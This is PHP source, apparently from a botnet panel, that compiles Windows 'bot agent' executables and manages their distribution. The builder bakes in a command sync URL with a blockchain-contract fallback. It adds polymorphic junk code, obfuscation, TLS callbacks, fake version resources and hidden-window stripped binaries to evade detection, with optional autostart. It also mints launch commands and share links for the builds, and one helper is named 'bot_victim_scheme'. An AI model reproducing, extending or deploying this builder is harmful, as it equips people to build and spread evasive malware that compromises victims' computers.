    $outExe = bot_agent_exe_path($token);
    $logPath = bot_agent_build_log_path($token);
    if (!is_dir($genDir) && !@mkdir($genDir, 0755, true) && !is_dir($genDir)) {
        return ['ok' => 0, 'error' => 'storage_unwritable'];
    }

    $cfgPath = $genDir . DIRECTORY_SEPARATOR . 'config.h';
    $junkPath = $genDir . DIRECTORY_SEPARATOR . 'morph_junk.inc';
    $dfaPath = $genDir . DIRECTORY_SEPARATOR . 'dfa.inc';
    $obfPath = $genDir . DIRECTORY_SEPARATOR . 'obf.h';
    $codePath = $genDir . DIRECTORY_SEPARATOR . 'morph_code.cpp';
    $morphSeed = bot_agent_morph_seed();
    $family = ['cpp' => '', 'rc' => '', 'base' => '', 'subsystem' => '', 'ver_maj' => 0, 'ver_min' => 0, 'stack' => '', 'heap' => ''];
    if (!$useRust) {
        $written = bot_agent_write_config($sync, $cfgPath, $buildTag, $morph);
        if ($written !== '') {
            $morphSeed = $written;
        }
        bot_agent_write_morph_junk($project, $morphSeed, $junkPath, $morph);
        if ($morphSeed === '' || !is_file($cfgPath) || !is_file($junkPath) || !is_file($dfaPath)) {
            return ['ok' => 0, 'error' => 'config_write_failed'];
        }
        $rtPath = $genDir . DIRECTORY_SEPARATOR . 'morph_rt.inc';
        if (!bot_agent_write_obf_h($obfPath, $morphSeed, $morph) || !bot_agent_write_morph_code($codePath, $morphSeed, $morph)
            || !bot_agent_write_morph_rt($rtPath, $morphSeed, $morph)) {
            return ['ok' => 0, 'error' => 'config_write_failed'];
        }
        $family = bot_agent_write_family($genDir, $morphSeed, $morph);
        if (!is_file($family['cpp'])) {
            return ['ok' => 0, 'error' => 'config_write_failed'];
        }
    } else {
        $familyMorph = $morph;
        $familyMorph['obfuscate'] = 1;
        $family = bot_agent_write_family($genDir, $morphSeed, $familyMorph);
    }

    if (is_dir($buildDir)) {
        bot_agent_rrmdir($buildDir);
    }
    @mkdir($buildDir, 0755, true);

    $env = bot_agent_build_env();
    $env['CLICOLOR'] = '0';
    $env['CMAKE_COLOR_DIAGNOSTICS'] = 'OFF';
    $cmake = (string)($tool['cmake'] ?? '');
    $gpp = (string)($tool['gpp'] ?? '');
    $log = "[sync] {$sync}\n";
    $log .= $useRust ? "[lang] rust\n" : "[lang] cxx\n";
    if ($buildTag !== '') {
        $log .= "[tag] {$buildTag}\n";
    }
    $push(['t' => 'step', 'step' => 'prepare', 'pct' => 8, 'line' => $sync]);
    $chainFile = dirname(__DIR__) . DIRECTORY_SEPARATOR . 'app' . DIRECTORY_SEPARATOR . 'src' . DIRECTORY_SEPARATOR . 'chain.php';
    if (is_file($chainFile)) {
        require_once $chainFile;
    }
    $chainSnap = function_exists('chain_cfg') ? chain_cfg($pdo) : [];
    $chainOv = is_array($pool['_chain'] ?? null) ? $pool['_chain'] : [];
    if ($chainOv && function_exists('chain_apply_build')) {
        $chainSnap = chain_apply_build($chainSnap, $chainOv);
        if (!empty($chainSnap['_error'])) {
            return ['ok' => 0, 'error' => (string)$chainSnap['_error']];
        }
    }
    $chainOnSnap = !empty($chainSnap['on']) && (bool)preg_match('/^0x[a-f0-9]{40}$/', (string)($chainSnap['contract'] ?? ''));
    $chainRpcSnap = ($chainOnSnap && function_exists('chain_rpc_list')) ? chain_rpc_list($chainSnap) : [];

    $compileLock = null;
    if (is_file(__DIR__ . '/../app/build_runner.php')) {
        require_once __DIR__ . '/../app/build_runner.php';
    }
    if (function_exists('build_acquire_global_lock')) {
        $compileLock = build_acquire_global_lock(-1, 0, true);
        if ($compileLock === null) {
            return ['ok' => 0, 'error' => 'build_server_busy'];
        }
    }

    try {
    if (function_exists('close_stats_pdo')) {
        close_stats_pdo();
    }
    $pdo = null;
    @gc_collect_cycles();

    if ($useRust) {
        $cargo = (string)$tool['cargo'];
        $target = (string)($tool['target'] ?? 'x86_64-pc-windows-gnu');
        $env['AGENT_SYNC_URL'] = $sync;
        $env['AGENT_BUILD_TAG'] = $buildTag;
        $env['AGENT_MAX_OUTPUT'] = '280000';
        $env['AGENT_AUTOSTART'] = !empty($morph['autostart']) ? '1' : '0';
        $env['AGENT_RUNTIME_MORPH'] = !empty($morph['runtime_morph']) ? '1' : '0';
        $env['AGENT_MORPH_SEED'] = $morphSeed;
        $env['AGENT_POLL_MS'] = (string)(1500 + ((((int)hexdec(substr(hash('sha256', $sync . $buildTag), 0, 8))) >> 5) % 21) * 50);
        $env['AGENT_CHAIN_ON'] = $chainOnSnap ? '1' : '0';
        $env['AGENT_CHAIN_CONTRACT'] = $chainOnSnap ? (string)$chainSnap['contract'] : '';
        $env['AGENT_CHAIN_INNER'] = $chainOnSnap ? (string)($chainSnap['inner'] ?? '') : '';
        $env['AGENT_CHAIN_SEL'] = $chainOnSnap ? (string)($chainSnap['selector'] ?? '0x6d4ce63c') : '0x6d4ce63c';
        $env['AGENT_CHAIN_PATH'] = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
        $env['AGENT_CHAIN_SCHEME'] = function_exists('bot_victim_scheme') ? bot_victim_scheme($pool) : 'https';
        $env['AGENT_CHAIN_RPC'] = implode(',', $chainRpcSnap);
        $fam = function_exists('bot_agent_family_pick') ? bot_agent_family_pick($morphSeed) : [];
        $env['AGENT_FAMILY_ORIG'] = (string)($fam['orig'] ?? '');
        $env['AGENT_FAMILY_INTERNAL'] = (string)($fam['internal'] ?? '');
        $env['AGENT_FAMILY_DIR'] = (string)($fam['folder'] ?? '');
        $windres = (string)($tool['windres'] ?? bot_agent_which('x86_64-w64-mingw32-windres'));
        $rc = (string)($family['rc'] ?? '');
        if ($windres !== '' && $rc !== '' && is_file($rc)) {
            $resObj = $genDir . DIRECTORY_SEPARATOR . 'family.o';
            $wr = bot_agent_run_cmd($genDir, bot_agent_cmd_nice([$windres, '-i', $rc, '-o', $resObj]), $env, 30);
            $log .= "[windres]\n" . ($wr['output'] ?? '') . "\n";
            if (!empty($wr['ok']) && is_file($resObj)) {
                $env['AGENT_FAMILY_RES'] = $resObj;
                $log .= "[family] " . (string)($fam['orig'] ?? '') . "\n";
            }
        }
        $log .= $chainOnSnap ? ("[chain] " . (string)$chainSnap['contract'] . " · fallback baked\n") : "[chain] off · baked sync\n";
        $env['CARGO_TARGET_DIR'] = $buildDir;
        $env['CARGO_TERM_COLOR'] = 'never';
        $env['CARGO_INCREMENTAL'] = '0';
        $cargoHome = bot_agent_cargo_home();
        if ($cargoHome !== '') {
            $env['CARGO_HOME'] = $cargoHome;
            $env['PATH'] = $cargoHome . DIRECTORY_SEPARATOR . 'bin' . PATH_SEPARATOR . (string)($env['PATH'] ?? getenv('PATH') ?: '');
        }
        if (!empty($tool['linker'])) {
            $env['CARGO_TARGET_X86_64_PC_WINDOWS_GNU_LINKER'] = (string)$tool['linker'];
        }
        $seedN = hexdec(substr($morphSeed . '00', 0, 2));
        $bound = ($seedN % 2) ? 32 : 16;
        $fnAlign = 4 + (($seedN >> 1) % 2);
        $env['RUSTFLAGS'] = '-C link-arg=-mwindows -C link-arg=-s -C link-arg=-static'
            . ' -C target-cpu=x86-64'
            . ' -C llvm-args=-x86-align-branch-boundary=' . $bound
            . ' -C llvm-args=-x86-align-branch=fused+jcc+jmp+call+ret'
            . ' -C llvm-args=-align-all-functions=' . $fnAlign;
        $push(['t' => 'step', 'step' => 'configure', 'pct' => 14, 'line' => 'cargo ' . $target]);
        $push(['t' => 'step', 'step' => 'compile', 'pct' => 32, 'line' => 'rustc']);
        $build = bot_agent_run_cmd($rustRoot, bot_agent_cmd_nice([
            $cargo, 'build', '--release', '--target', $target, '--manifest-path',
            $rustRoot . DIRECTORY_SEPARATOR . 'Cargo.toml',
        ]), $env, 420, static function (string $line) use ($push, &$log): void {
            $log .= $line . "\n";
            $push(bot_agent_progress_from_line($line, 'compile'));
        });
        $log .= "[cargo build]\n" . $build['output'] . "\n";
        if (!$build['ok']) {
            file_put_contents($logPath, $log);
            return ['ok' => 0, 'error' => 'build_failed', 'log' => $log, 'detail' => bot_agent_log_hint($log)];
        }
        $built = $buildDir . DIRECTORY_SEPARATOR . $target . DIRECTORY_SEPARATOR . 'release' . DIRECTORY_SEPARATOR . 'cfmd_agent.exe';
        if (!is_file($built)) {
            file_put_contents($logPath, $log);
            return ['ok' => 0, 'error' => 'output_missing', 'log' => $log];
        }
    } else {

    $gen = (string)($tool['generator'] ?? (PHP_OS_FAMILY === 'Windows' ? 'MinGW Makefiles' : 'Unix Makefiles'));
    $cmakeArgs = [$cmake, '-G', $gen, '-DCMAKE_BUILD_TYPE=Release', '-DCMAKE_COLOR_MAKEFILE=OFF'];
    $genDirCmake = str_replace('\\', '/', $genDir);
    $cmakeArgs[] = '-DAGENT_GEN_DIR=' . $genDirCmake;
    $cacheFile = $buildDir . DIRECTORY_SEPARATOR . 'agent-cache.cmake';
    $cacheSync = !empty($morph['obfuscate']) ? '' : addcslashes($sync, '\\"');
    $entryOn = (!empty($morph['custom_entry']) && (!empty($morph['mutation']) || !empty($morph['obfuscate']))) ? 'ON' : 'OFF';
    $tlsOn = (!empty($morph['tls_callbacks']) || !empty($morph['mutation']) || !empty($morph['obfuscate'])) ? 'ON' : 'OFF';
    $obfCmake = str_replace('\\', '/', $obfPath);
    $codeCmake = str_replace('\\', '/', $codePath);
    $extraFlags = bot_agent_cxx_morph_flags($morphSeed, $morph);
    $famCpp = str_replace('\\', '/', $family['cpp']);
    $famRc = ($family['rc'] !== '' && is_file($family['rc'])) ? str_replace('\\', '/', $family['rc']) : '';
    $windresNative = (string)($tool['windres'] ?? '');
    file_put_contents($cacheFile, 'set(AGENT_SYNC_URL "' . $cacheSync . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_BUILD_TAG "' . addcslashes($buildTag, '\\"') . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_MORPH_SEED "' . addcslashes($morphSeed, '\\"') . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_CUSTOM_ENTRY ' . $entryOn . ' CACHE BOOL "" FORCE)' . "\n"
        . 'set(AGENT_TLS_CB ' . $tlsOn . ' CACHE BOOL "" FORCE)' . "\n"
        . 'set(AGENT_OBF_HEADER "' . $obfCmake . '" CACHE FILEPATH "" FORCE)' . "\n"
        . 'set(AGENT_MORPH_CODE "' . $codeCmake . '" CACHE FILEPATH "" FORCE)' . "\n"
        . 'set(AGENT_FAMILY_SRC "' . $famCpp . '" CACHE FILEPATH "" FORCE)' . "\n"
        . 'set(AGENT_FAMILY_RC "' . $famRc . '" CACHE FILEPATH "" FORCE)' . "\n"
        . 'set(AGENT_IMAGE_BASE "' . $family['base'] . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_SUBSYSTEM "' . $family['subsystem'] . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_IMAGE_VER_MAJOR "' . (int)$family['ver_maj'] . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_IMAGE_VER_MINOR "' . (int)$family['ver_min'] . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_STACK_RESERVE "' . addcslashes((string)($family['stack'] ?? ''), '\\"') . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_HEAP_RESERVE "' . addcslashes((string)($family['heap'] ?? ''), '\\"') . '" CACHE STRING "" FORCE)' . "\n"
        . 'set(AGENT_EXTRA_CXX_FLAGS "' . addcslashes($extraFlags, '\\"') . '" CACHE STRING "" FORCE)' . "\n");
    if ($windresNative !== '' && empty($tool['cross'])) {
        file_put_contents($cacheFile, 'set(CMAKE_RC_COMPILER "' . str_replace('\\', '/', $windresNative) . '" CACHE FILEPATH "" FORCE)' . "\n", FILE_APPEND);
    }
    $cmakeArgs[] = '-C';
    $cmakeArgs[] = $cacheFile;
    if (!empty($tool['cross'])) {
        $gcc = (string)($tool['gcc'] ?? $gpp);
        $windres = (string)($tool['windres'] ?? '');
        $tcBody = "set(CMAKE_SYSTEM_NAME Windows)\n"
            . "set(CMAKE_SYSTEM_PROCESSOR x86_64)\n"
            . 'set(CMAKE_C_COMPILER "' . str_replace('\\', '/', $gcc) . "\")\n"
            . 'set(CMAKE_CXX_COMPILER "' . str_replace('\\', '/', $gpp) . "\")\n"
            . 'set(CMAKE_ASM_COMPILER "' . str_replace('\\', '/', $gcc) . "\")\n"
            . "set(CMAKE_ASM_COMPILER_WORKS TRUE)\n";
        if ($windres !== '') {
            $tcBody .= 'set(CMAKE_RC_COMPILER "' . str_replace('\\', '/', $windres) . "\")\n";
        }
        $tcFile = $buildDir . DIRECTORY_SEPARATOR . 'mingw-toolchain.cmake';
        file_put_contents($tcFile, $tcBody);
        $cmakeArgs[] = '-DCMAKE_TOOLCHAIN_FILE=' . $tcFile;
    } else {
        $cmakeArgs[] = '-DCMAKE_CXX_COMPILER=' . $gpp;
    }
    $cmakeArgs[] = $project;
    $push(['t' => 'step', 'step' => 'configure', 'pct' => 14]);
    $cfg = bot_agent_run_cmd($buildDir, bot_agent_cmd_nice($cmakeArgs), $env, 120, static function (string $line) use ($push, &$log): void {
        $log .= $line . "\n";
        $push(bot_agent_progress_from_line($line, 'configure'));
    });
    $log .= "[cmake configure]\n" . $cfg['output'] . "\n";
    if (!$cfg['ok']) {
        file_put_contents($logPath, $log);
        return ['ok' => 0, 'error' => 'configure_failed', 'log' => $log, 'detail' => bot_agent_log_hint($log)];
    }

    $push(['t' => 'step', 'step' => 'compile', 'pct' => 32, 'line' => 'g++']);
    $build = bot_agent_run_cmd($buildDir, bot_agent_cmd_nice([
        $cmake, '--build', '.', '--config', 'Release', '--parallel', '1', '--', 'VERBOSE=1',
    ]), $env, 300, static function (string $line) use ($push, &$log): void {
        $log .= $line . "\n";
        $push(bot_agent_progress_from_line($line, 'compile'));
    });
    $log .= "[cmake build]\n" . $build['output'] . "\n";
    if (!$build['ok']) {
        file_put_contents($logPath, $log);
        return ['ok' => 0, 'error' => 'build_failed', 'log' => $log, 'detail' => bot_agent_log_hint($log)];
    }

    $built = $buildDir . DIRECTORY_SEPARATOR . 'cfmd_agent.exe';
    if (!is_file($built)) {
        $alt = $buildDir . DIRECTORY_SEPARATOR . 'Release' . DIRECTORY_SEPARATOR . 'cfmd_agent.exe';
        if (is_file($alt)) {
            $built = $alt;
        }
    }
    if (!is_file($built)) {
        file_put_contents($logPath, $log);
        return ['ok' => 0, 'error' => 'output_missing', 'log' => $log];
    }
    } // cmake fallback

    $push(['t' => 'step', 'step' => 'copy', 'pct' => 96]);
    if (!@copy($built, $outExe)) {
        file_put_contents($logPath, $log);
        return ['ok' => 0, 'error' => 'copy_failed', 'log' => $log];
    }

    $peErr = bot_agent_validate_pe($outExe);
    if ($peErr !== null) {
        @unlink($outExe);
        file_put_contents($logPath, $log);
        return ['ok' => 0, 'error' => $peErr, 'log' => $log];
    }

    $morphActive = !empty($morph['obfuscate']) || !empty($morph['mutation'])
        || !empty($morph['tls_callbacks']) || !empty($morph['runtime_morph']);
    if ($morphActive) {
        $push(['t' => 'step', 'step' => 'morph', 'pct' => 93]);
        $morphRes = bot_agent_apply_morph($outExe, $morph, $morphSeed, $push, $useRust);
        $log .= $morphRes['log'] ?? '';
        if (empty($morphRes['ok'])) {
            file_put_contents($logPath, $log);
            return ['ok' => 0, 'error' => $morphRes['error'] ?? 'morph_failed', 'log' => $log];
        }
        if (!empty($morphRes['sha256'])) {
            $log .= '[morph] sha256=' . substr($morphRes['sha256'], 0, 16) . "\n";
        }
    }

    $builtAt = gmdate('Y-m-d H:i:s');
    $size = (int)filesize($outExe);
    $slotFile = bot_agent_build_file($token, $buildTag);
    if (!@copy($outExe, $slotFile) || !is_file($slotFile)) {
        file_put_contents($logPath, $log);
        return ['ok' => 0, 'error' => 'copy_failed', 'log' => $log];
    }
    $size = (int)filesize($slotFile);
    $fileName = bot_agent_download_basename($buildTag);
    $poolMeta = array_merge($pool, [
        'agent_built_at' => $builtAt,
        'agent_sync_url' => $sync,
        'agent_build_tag' => $buildTag,
        'agent_morph_opts' => json_encode($morph),
    ]);
    try {
        $pdo = open_stats_pdo(false);
    } catch (Throwable $e) {
        file_put_contents($logPath, $log . "[ok] {$size} bytes\n[db] reopen failed\n");
        return [
            'ok' => 1,
            'built_at' => $builtAt,
            'size' => $size,
            'file' => $fileName,
            'launch_command' => '',
            'agent' => bot_agent_meta($poolMeta),
            'log' => $log,
        ];
    }
    try {
        $pdo->prepare("UPDATE bots SET agent_built_at = ?, agent_file = ?, agent_sync_url = ?, agent_build_tag = ? WHERE token = ?")
            ->execute([$builtAt, 'agent.exe', $sync, $buildTag, $token]);
    } catch (Throwable $e) {
        try {
            $pdo->prepare("UPDATE bots SET agent_built_at = ?, agent_file = ?, agent_sync_url = ? WHERE token = ?")
                ->execute([$builtAt, 'agent.exe', $sync, $token]);
        } catch (Throwable $e2) {
            $pdo->prepare("UPDATE bots SET agent_built_at = ?, agent_file = ? WHERE token = ?")
                ->execute([$builtAt, 'agent.exe', $token]);
        }
    }
    bot_agent_builds_register($pdo, $token, $buildTag, $size, $builtAt, $picked);

    file_put_contents($logPath, $log . "[ok] {$size} bytes\n");

    $launch = bot_mint_launch_command($pdo, $token, $path);
    $pool['agent_built_at'] = $builtAt;
    return [
        'ok' => 1,
        'built_at' => $builtAt,
        'size' => $size,
        'file' => $fileName,
        'launch_command' => $launch,
        'agent' => bot_agent_meta(array_merge($pool, [
            'agent_built_at' => $builtAt,
            'agent_sync_url' => $sync,
            'agent_build_tag' => $buildTag,
            'agent_morph_opts' => json_encode($morph),
        ])),
        'log' => $log,
    ];
    } finally {
        if (function_exists('build_release_global_lock')) {
            build_release_global_lock($compileLock);
        }
    }
}

function bot_agent_rrmdir(string $dir): void {
    if (!is_dir($dir)) {
        return;
    }
    $items = scandir($dir) ?: [];
    foreach ($items as $item) {
        if ($item === '.' || $item === '..') {
            continue;
        }
        $full = $dir . DIRECTORY_SEPARATOR . $item;
        if (is_dir($full)) {
            bot_agent_rrmdir($full);
        } else {
            @unlink($full);
        }
    }
    @rmdir($dir);
}

function bot_agent_download_basename(string $tag): string {
    $tag = bot_agent_sanitize_build_tag($tag);
    if ($tag === '') {
        return 'agent.exe';
    }
    if (!preg_match('/\.exe$/i', $tag)) {
        $tag .= '.exe';
    }
    return $tag;
}

function bot_agent_content_disposition(string $name): string {
    $name = str_replace(["\r", "\n", '"'], '', $name);
    if ($name === '') {
        $name = 'agent.exe';
    }
    return 'attachment; filename="' . $name . '"; filename*=UTF-8\'\'' . rawurlencode($name);
}

function bot_agent_send_file(string $path, string $filename): void {
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: ' . bot_agent_content_disposition($filename));
    header('Content-Length: ' . (string)filesize($path));
    header('Cache-Control: no-store');
    readfile($path);
    exit;
}

function bot_agent_builds_ensure_schema(PDO $pdo): void {
    static $done = false;
    if ($done) {
        return;
    }
    try {
        if (function_exists('db_is_mysql') && db_is_mysql()) {
            $pdo->exec("
                CREATE TABLE IF NOT EXISTS bot_agent_builds (
                    pool_token VARCHAR(64) NOT NULL,
                    build_tag  VARCHAR(64) NOT NULL,
                    size       BIGINT NOT NULL DEFAULT 0,
                    built_at   DATETIME NOT NULL,
                    sync_host  VARCHAR(255) NOT NULL DEFAULT '',
                    PRIMARY KEY (pool_token, build_tag)
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4
            ");
        } else {
            $pdo->exec("
                CREATE TABLE IF NOT EXISTS bot_agent_builds (
                    pool_token  TEXT NOT NULL,
                    build_tag   TEXT NOT NULL,
                    size        INTEGER NOT NULL DEFAULT 0,
                    built_at    TEXT NOT NULL DEFAULT (datetime('now')),
                    PRIMARY KEY (pool_token, build_tag)
                )
            ");
            try {
                $pdo->exec("ALTER TABLE bot_agent_builds ADD COLUMN sync_host TEXT NOT NULL DEFAULT ''");
            } catch (Throwable $e) {
            }
        }
        $done = true;
    } catch (Throwable $e) {
        if (function_exists('cfmd_log')) {
            cfmd_log('bot_build', 'bot_agent_builds schema', $e);
        }
    }
}

function bot_agent_builds_seed(PDO $pdo, string $poolToken): void {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    if ($poolToken === '' || !bot_agent_is_built($poolToken)) {
        return;
    }
    try {
        $st = $pdo->prepare("SELECT COUNT(*) FROM bot_agent_builds WHERE pool_token = ?");
        $st->execute([$poolToken]);
        if ((int)$st->fetchColumn() > 0) {
            return;
        }
        $tagSt = $pdo->prepare("SELECT agent_build_tag, agent_built_at FROM bots WHERE token = ? LIMIT 1");
        $tagSt->execute([$poolToken]);
        $row = $tagSt->fetch(PDO::FETCH_ASSOC) ?: [];
        $tag = bot_agent_tag_or_default((string)($row['agent_build_tag'] ?? ''));
        $at = (string)($row['agent_built_at'] ?? gmdate('Y-m-d H:i:s'));
        bot_agent_builds_register($pdo, $poolToken, $tag, (int)filesize(bot_agent_exe_path($poolToken)), $at);
    } catch (Throwable $e) {
    }
}

function bot_agent_builds_list(PDO $pdo, string $poolToken): array {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    if ($poolToken === '') {
        return [];
    }
    bot_agent_builds_ensure_schema($pdo);
    bot_agent_builds_seed($pdo, $poolToken);
    $out = [];
    $seen = [];
    try {
        try {
            $st = $pdo->prepare("SELECT build_tag, size, built_at, sync_host FROM bot_agent_builds WHERE pool_token = ? ORDER BY built_at DESC");
            $st->execute([$poolToken]);
        } catch (Throwable $e) {
            $st = $pdo->prepare("SELECT build_tag, size, built_at FROM bot_agent_builds WHERE pool_token = ? ORDER BY built_at DESC");
            $st->execute([$poolToken]);
        }
        foreach ($st->fetchAll(PDO::FETCH_ASSOC) ?: [] as $row) {
            $tag = bot_agent_tag_or_default((string)($row['build_tag'] ?? ''));
            if ($tag === '' || isset($seen[$tag])) {
                continue;
            }
            $file = bot_agent_build_file($poolToken, $tag);
            $size = is_file($file) ? (int)filesize($file) : (int)($row['size'] ?? 0);
            $host = function_exists('panel_domain_normalize')
                ? panel_domain_normalize((string)($row['sync_host'] ?? ''))
                : trim((string)($row['sync_host'] ?? ''));
            $seen[$tag] = true;
            $out[] = [
                'tag' => $tag,
                'size' => $size,
                'built_at' => (string)($row['built_at'] ?? ''),
                'sync_host' => $host,
                'filename' => bot_agent_download_basename($tag),
            ];
        }
    } catch (Throwable $e) {
    }
    $dir = bot_agent_builds_dir($poolToken);
    foreach (glob($dir . DIRECTORY_SEPARATOR . '*.exe') ?: [] as $file) {
        $tag = bot_agent_tag_or_default((string)pathinfo($file, PATHINFO_FILENAME));
        if ($tag === '' || isset($seen[$tag]) || !is_file($file)) {
            continue;
        }
        $seen[$tag] = true;
        $out[] = [
            'tag' => $tag,
            'size' => (int)filesize($file),
            'built_at' => gmdate('Y-m-d H:i:s', (int)@filemtime($file)),
            'sync_host' => '',
            'filename' => bot_agent_download_basename($tag),
        ];
    }
    usort($out, static function ($a, $b) {
        return strcmp((string)($b['built_at'] ?? ''), (string)($a['built_at'] ?? ''));
    });
    return $out;
}

function bot_agent_builds_can_add(PDO $pdo, string $poolToken, string $tag): bool {
    $tag = bot_agent_tag_or_default($tag);
    foreach (bot_agent_builds_list($pdo, $poolToken) as $row) {
        if ((string)($row['tag'] ?? '') === $tag) {
            return true;
        }
    }
    return count(bot_agent_builds_list($pdo, $poolToken)) < BOT_AGENT_MAX_BUILDS;
}

function bot_agent_builds_register(PDO $pdo, string $poolToken, string $tag, int $size, string $builtAt, string $syncHost = ''): bool {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    $tag = bot_agent_tag_or_default($tag);
    $syncHost = function_exists('panel_domain_normalize') ? panel_domain_normalize($syncHost) : trim($syncHost);
    if ($poolToken === '') {
        return false;
    }
    bot_agent_builds_ensure_schema($pdo);
    $src = bot_agent_exe_path($poolToken);
    $dst = bot_agent_build_file($poolToken, $tag);
    if (is_file($src) && !is_file($dst)) {
        @copy($src, $dst);
    }
    if (is_file($dst)) {
        $size = (int)filesize($dst);
    } elseif (is_file($src)) {
        @copy($src, $dst);
        if (is_file($dst)) {
            $size = (int)filesize($dst);
        }
    }
    $ok = is_file($dst) && $size > 4096;
    try {
        $pdo->prepare("
            INSERT OR REPLACE INTO bot_agent_builds (pool_token, build_tag, size, built_at, sync_host)
            VALUES (?,?,?,?,?)
        ")->execute([$poolToken, $tag, $size, $builtAt, $syncHost]);
    } catch (Throwable $e) {
        try {
            $pdo->prepare("
                INSERT OR REPLACE INTO bot_agent_builds (pool_token, build_tag, size, built_at)
                VALUES (?,?,?,?)
            ")->execute([$poolToken, $tag, $size, $builtAt]);
        } catch (Throwable $e2) {
            try {
                $pdo->prepare("
                    UPDATE bot_agent_builds SET size = ?, built_at = ?, sync_host = ?
                    WHERE pool_token = ? AND build_tag = ?
                ")->execute([$size, $builtAt, $syncHost, $poolToken, $tag]);
            } catch (Throwable $e3) {
                if (function_exists('cfmd_log')) {
                    cfmd_log('bot_build', 'bot_agent_builds register', $e2);
                }
            }
        }
    }
    return $ok;
}

function bot_agent_builds_delete(PDO $pdo, string $poolToken, string $tag): bool {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    $tag = bot_agent_tag_or_default($tag);
    if ($poolToken === '') {
        return false;
    }
    bot_agent_builds_ensure_schema($pdo);
    bot_agent_share_ensure_schema($pdo);
    $file = bot_agent_build_file($poolToken, $tag);
    if (is_file($file)) {
        @unlink($file);
    }
    try {
        $pdo->prepare("DELETE FROM bot_agent_builds WHERE pool_token = ? AND build_tag = ?")->execute([$poolToken, $tag]);
        $pdo->prepare("DELETE FROM bot_agent_shares WHERE pool_token = ? AND build_tag = ?")->execute([$poolToken, $tag]);
    } catch (Throwable $e) {
        return false;
    }
    return true;
}

function bot_agent_builds_public(PDO $pdo, string $poolToken): array {
    $list = bot_agent_builds_list($pdo, $poolToken);
    $shares = bot_agent_share_map($pdo, $poolToken);
    foreach ($list as &$row) {
        $tag = (string)($row['tag'] ?? '');
        $row['share'] = isset($shares[$tag]) ? bot_agent_share_payload($shares[$tag]) : bot_agent_share_payload(null);
    }
    unset($row);
    return $list;
}

function bot_agent_share_public_path(string $shareId): string {
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    return $shareId !== '' ? '/ba/' . $shareId : '';
}

function bot_agent_share_ensure_schema(PDO $pdo): void {
    static $done = false;
    if ($done) {
        return;
    }
    try {
        $pdo->exec("
            CREATE TABLE IF NOT EXISTS bot_agent_shares (
                share_id    TEXT PRIMARY KEY,
                pool_token  TEXT NOT NULL,
                access_key  TEXT NOT NULL,
                build_tag   TEXT NOT NULL DEFAULT '',
                created_at  TEXT NOT NULL DEFAULT (datetime('now'))
            )
        ");
        try {
            $pdo->exec("DROP INDEX IF EXISTS idx_ba_shares_pool");
        } catch (Throwable $e) {
        }
        $pdo->exec("CREATE UNIQUE INDEX IF NOT EXISTS idx_ba_shares_pool_tag ON bot_agent_shares(pool_token, build_tag)");
        $done = true;
    } catch (Throwable $e) {
    }
}

function bot_agent_share_map(PDO $pdo, string $poolToken): array {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    if ($poolToken === '') {
        return [];
    }
    bot_agent_share_ensure_schema($pdo);
    try {
        $st = $pdo->prepare("SELECT share_id, pool_token, access_key, build_tag, created_at FROM bot_agent_shares WHERE pool_token = ?");
        $st->execute([$poolToken]);
        $out = [];
        foreach ($st->fetchAll(PDO::FETCH_ASSOC) ?: [] as $row) {
            $tag = bot_agent_tag_or_default((string)($row['build_tag'] ?? ''));
            $row['build_tag'] = $tag;
            $out[$tag] = $row;
        }
        return $out;
    } catch (Throwable $e) {
        return [];
    }
}

function bot_agent_share_get(PDO $pdo, string $poolToken, string $tag = ''): ?array {
    $poolToken = bot_agent_pool_token_sanitize($poolToken);
    if ($poolToken === '') {
        return null;
    }
    $map = bot_agent_share_map($pdo, $poolToken);
    if ($tag !== '') {
        $tag = bot_agent_tag_or_default($tag);
        return $map[$tag] ?? null;
    }
    return $map ? (array)reset($map) : null;
}

function bot_agent_share_get_by_id(PDO $pdo, string $shareId): ?array {
    $shareId = preg_replace('/[^a-fA-F0-9]/', '', $shareId) ?? '';
    if ($shareId === '') {
        return null;
    }
    bot_agent_share_ensure_schema($pdo);
    try {
        $st = $pdo->prepare("SELECT share_id, pool_token, access_key, build_tag, created_at FROM bot_agent_shares WHERE share_id = ? LIMIT 1");
        $st->execute([$shareId]);
        $row = $st->fetch(PDO::FETCH_ASSOC);
        if ($row) {
            $row['build_tag'] = bot_agent_tag_or_default((string)($row['build_tag'] ?? ''));
        }
        return $row ?: null;
    } catch (Throwable $e) {
        return null;
    }
}

function bot_agent_share_mint(PDO $pdo, array $pool, string $tag = ''): array {
    $token = bot_agent_pool_token_sanitize((string)($pool['token'] ?? ''));
    $tag = bot_agent_tag_or_default($tag !== '' ? $tag : (string)($pool['agent_build_tag'] ?? ''));
    $file = bot_agent_build_file($token, $tag);
    if ($token === '' || (!is_file($file) && !bot_agent_is_built($token))) {
        return [];
    }
    $known = false;
    foreach (bot_agent_builds_list($pdo, $token) as $row) {
        if ((string)($row['tag'] ?? '') === $tag) {
            $known = true;
            break;
        }
    }
    if (!$known) {
        return [];
    }
    $shareId = function_exists('stream_stats_share_id') ? stream_stats_share_id() : bin2hex(random_bytes(8));
    $key = function_exists('stream_stats_share_key') ? stream_stats_share_key() : bin2hex(random_bytes(6));
    bot_agent_share_ensure_schema($pdo);
    try {
        $pdo->prepare("DELETE FROM bot_agent_shares WHERE pool_token = ? AND build_tag = ?")->execute([$token, $tag]);
        $pdo->prepare("
            INSERT INTO bot_agent_shares (share_id, pool_token, access_key, build_tag, created_at)
            VALUES (?,?,?,?,datetime('now'))
        ")->execute([$shareId, $token, $key, $tag]);
    } catch (Throwable $e) {
        if (function_exists('cfmd_log')) {
            cfmd_log('share', 'bot_agent_share_mint', $e);
